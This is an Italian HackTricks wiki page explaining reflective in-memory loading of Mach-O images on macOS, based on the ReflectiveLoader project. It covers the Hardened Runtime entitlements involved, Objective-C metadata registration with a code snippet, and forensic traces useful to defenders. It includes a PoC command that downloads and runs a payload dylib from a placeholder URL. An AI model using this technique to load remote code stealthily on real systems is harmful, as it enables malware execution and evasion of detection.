# <span class="translation-source-anchor" id="reflective-mach-o-loading-on-macos"></span>Caricamento riflessivo di Mach-O su macOS

{{#include ../../../banners/hacktricks-training.md}}

Un caricatore riflessivo mappa un’immagine Mach-O a partire da byte già presenti nel proprio processo, quindi la collega ed esegue i relativi inizializzatori senza chiedere al caricatore di sistema di aprire un file payload. Si tratta di **esecuzione di codice all’interno del processo**, non di un’escalation dei privilegi né di un meccanismo per iniettare codice in un processo remoto.<sup>[[2]](#references)</sup>

Sulle versioni recenti di macOS, il vecchio percorso `NSCreateObjectFileImageFromMemory`/`NSLinkModule` scrive l’immagine su disco. ReflectiveLoader incorpora invece codice di caricamento dyld più datato di Apple; Wardle ne ha dimostrato il funzionamento su macOS 15 e 26.<sup>[[2]](#references)[[3]](#references)</sup>

Se il caricatore usa Hardened Runtime, il codice non firmato in memoria richiede un’eccezione per la memoria eseguibile, ad esempio `com.apple.security.cs.allow-unsigned-executable-memory` o `com.apple.security.cs.disable-executable-page-protection`; altrimenti l’esecuzione viene bloccata dai controlli di firma del codice. Si tratta di un vincolo di firma del caricatore, non di un meccanismo di elevazione dei privilegi. Consulta il [riferimento ai diritti di macOS](../macos-security-protections/macos-dangerous-entitlements.md#comapplesecuritycsallow-unsigned-executable-memory).<sup>[[2]](#references)</sup>

Per la PoC, fornisci un URL che serva un **bundle, framework o dylib** Mach-O grezzo. Il suo `main.mm` rifiuta i download vuoti e specifica che i payload che usano `LC_DYLD_CHAINED_FIXUPS` non sono supportati. È accettato anche un percorso locale, ma questo input non costituisce un flusso di lavoro senza file. La modalità URL legge i byte in `NSData` e passa il buffer e la lunghezza a `custom_dlopen_from_memory`.<sup>[[4]](#references)</sup>

```bash
./PoC 'https://example.invalid/payload.dylib'
```

Il caricatore incorporato chiama `ImageLoaderMachO::instantiateFromMemory`, quindi `image->link`. Registra i metadati Objective-C **dopo il collegamento ma prima di** `image->runInitializers`, che esegue i costruttori.<sup>[[5]](#references)</sup> Senza la registrazione, un costruttore che invia un messaggio Objective-C può fallire con `unrecognized selector sent to instance`.<sup>[[3]](#references)</sup> Consulta il [flusso normale di caricamento delle immagini di dyld](macos-library-injection/macos-dyld-process.md#flow) e il [riferimento alle sezioni Mach-O](../macos-files-folders-and-binaries/universal-binaries-and-mach-o-format.md#objective-c-common-sections).

## <span class="translation-source-anchor" id="activating-objective-c-metadata"></span>Attivazione dei metadati Objective-C

A differenza del normale caricamento di dyld, incorporare il vecchio caricatore di immagini non rende automaticamente utilizzabili da `libobjc` i metadati Objective-C del payload.<sup>[[3]](#references)</sup> L’approccio di LLVM JIT adattato esamina le sezioni Objective-C `__DATA` e `__DATA_CONST` mappate, quindi esegue i passaggi seguenti prima dell’esecuzione dei costruttori:<sup>[[1]](#references)[[5]](#references)[[6]](#references)</sup>

1. Esamina `__objc_selrefs` procedendo per incrementi di `sizeof(SEL)`. Per ciascun selettore non nullo, ricavane il nome con `sel_getName`, passalo a `sel_registerName` e sostituisci il puntatore della sezione con il `SEL` canonico.
2. Raccoglie le classi da `__objc_classlist` e le registra con `objc_readClassPair`, risolvendo prima le dipendenze dalle superclassi.
3. Riscrive i riferimenti in `__objc_classrefs` e `__objc_superrefs` affinché puntino alle classi o metaclassi registrate, e collega i metodi delle categorie da `__objc_catlist`.

Ad esempio, la correzione dei selettori in `ObjCRuntime.cpp` equivale a:<sup>[[6]](#references)</sup>

```objectivec
for (uint8_t *cursor = sectionStart;
     cursor < sectionStart + selRefsSectionSize;
     cursor += sizeof(SEL)) {
    SEL *selector = (SEL *)cursor;
    if (*selector == NULL) continue;
    *selector = sel_registerName(sel_getName(*selector));
}
```

La PoC si basa sul comportamento interno del runtime Objective-C e non supporta tutte le funzionalità del formato Mach-O, quindi il suo codice di registrazione è un riferimento implementativo, non un caricatore generico pronto all’uso.<sup>[[1]](#references)[[4]](#references)[[6]](#references)</sup> La registrazione è necessaria per le classi e i metodi Apple referenziati oltre che per le classi definite dal payload.<sup>[[3]](#references)</sup>

Un'immagine caricata in modo riflessivo non compare in `dyld_all_image_infos` nei test dell'autore. Le sue mappature eseguibili anonime possono invece comparire come regioni `dylib` senza nome in `vmmap`; i frame campionati possono essere visualizzati come `<unknown binary>`. Si tratta di indizi utili per l'ispezione, non di un'attribuzione attendibile a questo loader; inoltre, l'accesso alle informazioni sui task di un altro processo è soggetto a limitazioni legate agli entitlement. Consulta [Dump della memoria su macOS](../macos-files-folders-and-binaries/macos-memory-dumping.md) per conoscere le limitazioni relative all'accesso ai processi.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [LLVM JIT, Objective-C e Swift su macOS: raccolta di conoscenze](https://stanislaw.github.io/2018-09-03-llvm-jit-objc-and-swift-knowledge-dump.html)
- [2] [Ripristinare il caricamento riflessivo del codice su macOS (Parte I)](https://objective-see.org/blog/blog_0x7C.html)
- [3] [Ripristinare il caricamento riflessivo del codice su macOS (Parte II)](https://objective-see.org/blog/blog_0x82.html)
- [4] [PoC di ReflectiveLoader, main.mm](https://github.com/pwardle/ReflectiveLoader/blob/main/PoC/PoC/main.mm)
- [5] [ReflectiveLoader, custom_dlfcn.cpp](https://github.com/pwardle/ReflectiveLoader/blob/main/loader/src/custom_dlfcn.cpp)
- [6] [ReflectiveLoader, ObjCRuntime.cpp](https://github.com/pwardle/ReflectiveLoader/blob/main/loader/src/ObjCRuntime.cpp)
